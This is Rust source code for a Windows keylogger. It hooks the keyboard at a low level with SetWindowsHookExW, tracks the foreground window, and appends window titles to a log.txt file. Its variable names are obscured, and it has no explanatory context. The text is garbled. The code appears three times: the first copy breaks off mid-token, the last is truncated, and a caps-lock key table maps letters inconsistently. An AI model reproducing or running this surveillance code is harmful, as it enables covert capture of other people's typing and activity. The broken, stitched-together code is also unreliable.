use std::ptr::null_mut;
use std::fs::OpenOptions;
use std::io::Write;
use winapi::shared::minwindef::{LPARAM, LRESULT, WPARAM};
use winapi::um::libloaderapi::GetModuleHandleW;
use winapi::um::winuser::{CallNextHookEx, DispatchMessageW, GetForegroundWindow, GetKeyState, GetMessageW, GetWindowTextW, TranslateMessage, UnhookWindowsHookEx, HC_ACTION, KBDLLHOOKSTRUCT, VK_ADD, VK_BACK, VK_CANCEL, VK_CAPITAL, VK_CLEAR, VK_CONTROL, VK_DECIMAL, VK_DELETE, VK_DIVIDE, VK_DOWN, VK_END, VK_ESCAPE, VK_HELP, VK_HOME, VK_INSERT, VK_LCONTROL, VK_LEFT, VK_LSHIFT, VK_LWIN, VK_MENU, VK_MULTIPLY, VK_NEXT, VK_NUMLOCK, VK_NUMPAD0, VK_NUMPAD1, VK_NUMPAD2, VK_NUMPAD3, VK_NUMPAD4, VK_NUMPAD5, VK_NUMPAD6, VK_NUMPAD7, VK_NUMPAD8, VK_NUMPAD9, VK_OEM_1, VK_OEM_2, VK_OEM_3, VK_OEM_4, VK_OEM_5, VK_OEM_6, VK_OEM_7, VK_OEM_CLEAR, VK_OEM_COMMA, VK_OEM_MINUS, VK_OEM_PERIOD, VK_OEM_PLUS, VK_PAUSE, VK_PLAY, VK_PRINT, VK_PRIOR, VK_RCONTROL, VK_RETURN, VK_RIGHT, VK_RSHIFT, VK_RWIN, VK_SCROLL, VK_SELECT, VK_SEPARATOR, VK_SHIFT, VK_SLEEP, VK_SNAPSHOT, VK_SPACE, VK_SUBTRACT, VK_TAB, VK_UP, VK_ZOOM, WM_KEYDOWN, WM_KEYUP, WM_SYSKEYDOWN};
static mut x1: bool = false;
static mut x2: *mut winapi::shared::windef::HWND__ = null_mut();
static mut x3: winapi::shared::windef::HHOOK = null_mut();
unsafe extern "system" fn x4(n_code: i32, w_param: WPARAM, l_param: LPARAM) -> LRESULT {
    if n_code == HC_ACTION {
        let p = &*(l_param as *const KBDLLHOOKSTRUCT);
        if w_param == WM_KEYDOWN as usize || w_param == WM_SYSKEYDOWN as usize {
            let x5 = (GetKeyState(VK_CAPITAL) & 0x0001) != 0;
            let x6 = GetForegroundWindow();
            if x6 != x2 {
                x2 = x6;
                let mut x7 = vec![0u16; 256];
                GetWindowTextW(x6, x7.as_mut_ptr(), 256);
                let x8 = String::from_utf16_lossy(&x7);
                x9(&format!("\n\n[Window: {}]\n", x8.trim_end_matches('\0')));
            }
            let x10 = match p.vkCode as i32 {
                0x41 => if x5 { if x1 { "A" } else { "a" } } else { if x1 { "A" } else { "a" } },
                0x42 => if x5 { if x1 { "B" } else { "b" } } else { if x1 { "B" } else { "b" } },
                0x43 => if x5 { if x1 { "c" } else { "C" } } else { if x1 { "C" } else { "c" } },
                0x44 => if x5 { if x1 { "d" } else { "D" } } else { if x1 { "D" } else { "d" } },
                0x45 => if x5 { if x1 { "e" } else { "E" } } else { if x1 { "E" } else { "e" } },
                0x46 => if x5 { if x1 { "f" } else { "F" } } else { if x1 { "F" } else { "f" } },
                0x47 => if x5 { if x1 { "g" } else { "G" } } else { if x1 { "G" } else { "g" } },
                0x48 => if x5 { if x1 { "h" } else { "H" } } else { if x1 { "H" } else { "h" } },
                0x49 => if x5 { if x1 { "i" } else { "I" } } else { if x1 { "I" } else { "i" } },
                0
use std::ptr::null_mut;
use std::fs::OpenOptions;
use std::io::Write;
use winapi::shared::minwindef::{LPARAM, LRESULT, WPARAM};
use winapi::um::libloaderapi::GetModuleHandleW;
use winapi::um::winuser::{CallNextHookEx, DispatchMessageW, GetForegroundWindow, GetKeyState, GetMessageW, GetWindowTextW, TranslateMessage, UnhookWindowsHookEx, HC_ACTION, KBDLLHOOKSTRUCT, VK_ADD, VK_BACK, VK_CANCEL, VK_CAPITAL, VK_CLEAR, VK_CONTROL, VK_DECIMAL, VK_DELETE, VK_DIVIDE, VK_DOWN, VK_END, VK_ESCAPE, VK_HELP, VK_HOME, VK_INSERT, VK_LCONTROL, VK_LEFT, VK_LSHIFT, VK_LWIN, VK_MENU, VK_MULTIPLY, VK_NEXT, VK_NUMLOCK, VK_NUMPAD0, VK_NUMPAD1, VK_NUMPAD2, VK_NUMPAD3, VK_NUMPAD4, VK_NUMPAD5, VK_NUMPAD6, VK_NUMPAD7, VK_NUMPAD8, VK_NUMPAD9, VK_OEM_1, VK_OEM_2, VK_OEM_3, VK_OEM_4, VK_OEM_5, VK_OEM_6, VK_OEM_7, VK_OEM_CLEAR, VK_OEM_COMMA, VK_OEM_MINUS, VK_OEM_PERIOD, VK_OEM_PLUS, VK_PAUSE, VK_PLAY, VK_PRINT, VK_PRIOR, VK_RCONTROL, VK_RETURN, VK_RIGHT, VK_RSHIFT, VK_RWIN, VK_SCROLL, VK_SELECT, VK_SEPARATOR, VK_SHIFT, VK_SLEEP, VK_SNAPSHOT, VK_SPACE, VK_SUBTRACT, VK_TAB, VK_UP, VK_ZOOM, WM_KEYDOWN, WM_KEYUP, WM_SYSKEYDOWN};
static mut x1: bool = false;
static mut x2: *mut winapi::shared::windef::HWND__ = null_mut();
static mut x3: winapi::shared::windef::HHOOK = null_mut();
unsafe extern "system" fn x4(n_code: i32, w_param: WPARAM, l_param: LPARAM) -> LRESULT {
    if n_code == HC_ACTION {
        let p = &*(l_param as *const KBDLLHOOKSTRUCT);
        if w_param == WM_KEYDOWN as usize || w_param == WM_SYSKEYDOWN as usize {
            let x5 = (GetKeyState(VK_CAPITAL) & 0x0001) != 0;
            let x6 = GetForegroundWindow();
            if x6 != x2 {
                x2 = x6;
                let mut x7 = vec![0u16; 256];
                GetWindowTextW(x6, x7.as_mut_ptr(), 256);
                let x8 = String::from_utf16_lossy(&x7);
                let x9 = |s: &str| {
                    let mut file = OpenOptions::new().append(true).create(true).open("log.txt").unwrap();
                    file.write_all(s.as_bytes()).unwrap();
                };
                x9(&format!("\n\n[Window: {}]\n", x8.trim_end_matches('\0')));
            }
        }
    }
    CallNextHookEx(x3, n_code, w_param, l_param)
}
fn main() {
    unsafe {
        x3 = winapi::um::winuser::SetWindowsHookExW(13, Some(x4), GetModuleHandleW(std::ptr::null()), 0);
        let mut msg = std::mem::MaybeUninit::uninit();
        loop {
            if GetMessageW(msg.as_mut_ptr(), std::ptr::null_mut(), 0, 0) == 0 {
                break;
            }
            TranslateMessage(msg.as_ptr());
            DispatchMessageW(msg.as_ptr());
        }
        UnhookWindowsHookEx(x3);
    }
}

use std::ptr::null_mut;
use std::fs::OpenOptions;
use std::io::Write;
use winapi::shared::minwindef::{LPARAM, LRESULT, WPARAM};
use winapi::um::libloaderapi::GetModuleHandleW;
use winapi::um::winuser::{CallNextHookEx, DispatchMessageW, GetForegroundWindow, GetKeyState, GetMessageW, GetWindowTextW, TranslateMessage, UnhookWindowsHookEx, HC_ACTION, KBDLLHOOKSTRUCT, VK_ADD, VK_BACK, VK_CANCEL, VK_CAPITAL, VK_CLEAR, VK_CONTROL, VK_DECIMAL, VK_DELETE, VK_DIVIDE, VK_DOWN, VK_END, VK_ESCAPE, VK_HELP, VK_HOME, VK_INSERT, VK_LCONTROL, VK_LEFT, VK_LSHIFT, VK_LWIN, VK_MENU, VK_MULTIPLY, VK_NEXT, VK_NUMLOCK, VK_NUMPAD0, VK_NUMPAD1, VK_NUMPAD2, VK_NUMPAD3, VK_NUMPAD4, VK_NUMPAD5, VK_NUMPAD6, VK_NUMPAD7, VK_NUMPAD8, VK_NUMPAD9, VK_OEM_1, VK_OEM_2, VK_OEM_3, VK_OEM_4, VK_OEM_5, VK_OEM_6, VK_OEM_7, VK_OEM_CLEAR, VK_OEM_COMMA, VK_OEM_MINUS, VK_OEM_PERIOD, VK_OEM_PLUS, VK_PAUSE, VK_PLAY, VK_PRINT, VK_PRIOR, VK_RCONTROL, VK_RETURN, VK_RIGHT, VK_RSHIFT, VK_RWIN, VK_SCROLL, VK_SELECT, VK_SEPARATOR, VK_SHIFT, VK_SLEEP, VK_SNAPSHOT, VK_SPACE, VK_SUBTRACT, VK_TAB, VK_UP, VK_ZOOM, WM_KEYDOWN, WM_KEYUP, WM_SYSKEYDOWN};
static mut x1: bool = false;
static mut x2: *mut winapi::shared::windef::HWND__ = null_mut();
static mut x3: winapi::shared::windef::HHOOK = null_mut();
unsafe extern "system" fn x4(n_code: i32, w_param: WPARAM, l_param: LPARAM) -> LRESULT {
    if n_code == HC_ACTION {
        let p = &*(l_param as *const KBDLLHOOKSTRUCT);
        if w_param == WM_KEYDOWN as usize || w_param == WM_SYSKEYDOWN as usize {
            let x5 = (GetKeyState(VK_CAPITAL) & 0x0001) != 0;
            let x6 = GetForegroundWindow();
            if x6 != x2 {
                x2 = x6;
                let mut x7 = vec![0u16; 256];
                GetWindowTextW(x6, x7.as_mut_ptr(), 256);
                let x8 = String::from_utf16_lossy(&x7);
                let x9 = |s: &str| {
                    let mut file = OpenOptions::new().append(true).create(true).open("log.txt").unwrap();
                    file.write_all(s.as_bytes()).unwrap();
                };
                x9(&format!("\n\n[Window: {}]\n", x8.trim_end_matches('\0')));
            }
